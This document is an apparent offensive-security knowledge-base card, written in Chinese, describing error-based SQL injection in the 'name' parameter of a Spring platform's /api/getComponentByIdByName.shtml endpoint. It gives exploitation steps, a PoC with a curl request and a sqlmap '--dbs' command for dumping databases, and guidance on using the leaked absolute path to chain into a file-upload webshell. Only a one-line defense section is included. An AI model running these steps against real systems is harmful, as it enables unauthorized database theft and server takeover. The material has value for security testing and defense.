---
id: web-generic-sqli-spring-component-name-error-injection
title: Spring 平台组件查询接口 /api/getComponentByIdByName.shtml name 参数单引号报错注入并泄漏绝对路径
type: scenario
domain: web
path: web/generic/sqli
technique: spring-component-name-error-sqli
tags:
- sqli
- error-based
- spring
- java
- mysql
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-16'
updated: '2026-11-16'
verification:
  verified_by: verifier-V865
  verified_at: '2026-11-16T16:41:10+08:00'
  notes: '已对照原文与图11/12核对：图11 请求为 GET /api/getComponentByIdByName.shtml?name=test''（已按图更正原卡端点名 getComponentById），响应 BadSqlGrammarException + MySQLSyntaxErrorException + SQL: select * from sm_component where name = ''test'''' + /usr/local/test/webapps/ROOT/WEB-INF/classes/mappings/base-mapper.xml（中间段截图遮挡，按原文正文补全）；图12 sqlmap available databases 4 个：dbl/information_schema/mysql/第4个名称遮挡形如 *_test（已把原卡的 xx_test 改为不可完整辨认）。无产品版本设置；无 CVE、无 sources/source_url；sqlmap 未复跑'
url: /docs/web/generic/sqli/web-generic-sqli-spring-component-name-error-injection/
draft: false
kb_aliases:
- getComponentByIdByName SQL 注入
- name 单引号报错
- BadSqlGrammarException
- 报错回显 base-mapper.xml
---

## 一句话结论

Spring 平台的 `/api/getComponentByIdByName.shtml?name=` 直接把 `name` 拼进 SQL，单引号即触发 `BadSqlGrammarException`，错误页回显 SQL 语句、数据库异常与 MyBatis 映射文件绝对路径；sqlmap 可直接拖库。

## 原理

- `name=test'` 使 SQL 语法错误，`org.springframework.jdbc.BadSqlGrammarException` 异常页回显 `SQL: select * from sm_component where name = 'test''`、`Exception: com.mysql.jdbc.exceptions.jdbc4.MySQLSyntaxErrorException` 以及 `/usr/local/test/webapps/ROOT/WEB-INF/classes/mappings/base-mapper.xml`。
- 报错页本身就是注入回显通道，同时泄漏应用绝对路径与 DB 类型；sqlmap 识别后列出库名（dbl、information_schema、mysql，以及第 4 个名称部分被遮挡、形如 `*_test` 的库，原文截图中不可完整辨认）。

## 触发条件

- 接口可访问，`name` 参数拼接 SQL，异常信息对外回显。
- 数据库为 MySQL（报错方言）。

## 利用步骤

1. `GET /api/getComponentByIdByName.shtml?name=test'` 观察 500 错误页。
2. sqlmap `-u` 该 URL 并标记 `name` 参数，`--dbs` 拖库。
3. 从错误页读取映射文件绝对路径，定位 Web 根与上传目录（衔接上传穿越 getshell）。

## PoC

```bash
curl -s "http://target/api/getComponentByIdByName.shtml?name=test'"
sqlmap -u "http://target/api/getComponentByIdByName.shtml?name=test" -p name --dbs --batch
```

## 变体与关联

- 与报错注入通用技术 [[web-generic-sqli-error-based-extraction]] 同类；本卡记录该接口的报错页同时泄漏绝对路径，可用于 [[web-generic-file-upload-projectkey-path-traversal-jsp-webshell]]。

## 检测与防御

- 参数化查询；关闭异常堆栈回显；WAF 拦截单引号/报错特征。
